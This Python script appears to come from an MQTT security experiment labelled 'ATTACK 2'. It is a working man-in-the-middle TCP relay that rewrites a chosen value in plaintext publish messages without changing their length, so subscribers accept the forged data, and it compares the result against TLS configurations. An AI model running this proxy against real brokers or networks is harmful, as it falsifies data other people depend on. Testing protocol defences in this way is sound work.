#!/usr/bin/env python3
"""ATTACK 2 - On-path MiTM, length-preserving payload tampering.

Threat: an attacker positioned between client and broker (e.g. via ARP
spoofing on a real LAN) rewrites message payloads in flight. Keeping the
byte length identical avoids disturbing the MQTT Remaining Length field,
so the broker and subscribers accept the forged value.

This script is a TCP relay. Point a *plaintext* publisher at this proxy
(PROXY_PORT) instead of the broker; it forwards to the real broker and
rewrites MATCH->REPLACE (same length) in the byte stream.

Expected:  C0/C1 (plaintext) -> subscribers see the tampered value.
           C2/C3 (TLS)        -> bytes are encrypted; MATCH never appears,
                                  nothing can be rewritten; integrity holds.

Usage:  PROXY_PORT=1884 BROKER_HOST=127.0.0.1 BROKER_PORT=1883 \
        MATCH=24.56 REPLACE=999.9 python3 02_mitm_tamper.py
        (REPLACE is right-padded/truncated to MATCH's length)
"""
import os
import socket
import threading

LISTEN = int(os.environ.get("PROXY_PORT", "1884"))
BHOST = os.environ.get("BROKER_HOST", "127.0.0.1")
BPORT = int(os.environ.get("BROKER_PORT", "1883"))
MATCH = os.environ.get("MATCH", "24.56").encode()
REPLACE = os.environ.get("REPLACE", "999.9").encode()
# length-preserving: force REPLACE to exactly len(MATCH)
REPLACE = (REPLACE + b" " * len(MATCH))[: len(MATCH)]

tampered = [0]


def pump(src, dst, rewrite):
    try:
        while True:
            data = src.recv(4096)
            if not data:
                break
            if rewrite and MATCH in data:
                data = data.replace(MATCH, REPLACE)
                tampered[0] += 1
                print(f"[mitm] rewrote {MATCH!r} -> {REPLACE!r} "
                      f"(count={tampered[0]})")
            dst.sendall(data)
    except Exception:
        pass
    finally:
        for s in (src, dst):
            try:
                s.close()
            except Exception:
                pass


def handle(client):
    upstream = socket.create_connection((BHOST, BPORT))
    # client->broker is where PUBLISH payloads travel: rewrite that direction
    threading.Thread(target=pump, args=(client, upstream, True), daemon=True).start()
    threading.Thread(target=pump, args=(upstream, client, False), daemon=True).start()


def main():
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", LISTEN))
    srv.listen(50)
    print(f"[mitm] on-path proxy :{LISTEN} -> {BHOST}:{BPORT}, "
          f"rewrite {MATCH!r}->{REPLACE!r}")
    print("[mitm] point a plaintext publisher at this port; Ctrl-C to stop")
    try:
        while True:
            cli, _ = srv.accept()
            threading.Thread(target=handle, args=(cli,), daemon=True).start()
    except KeyboardInterrupt:
        print(f"\n[mitm] RESULT: tampered {tampered[0]} payload(s)")


if __name__ == "__main__":
    main()
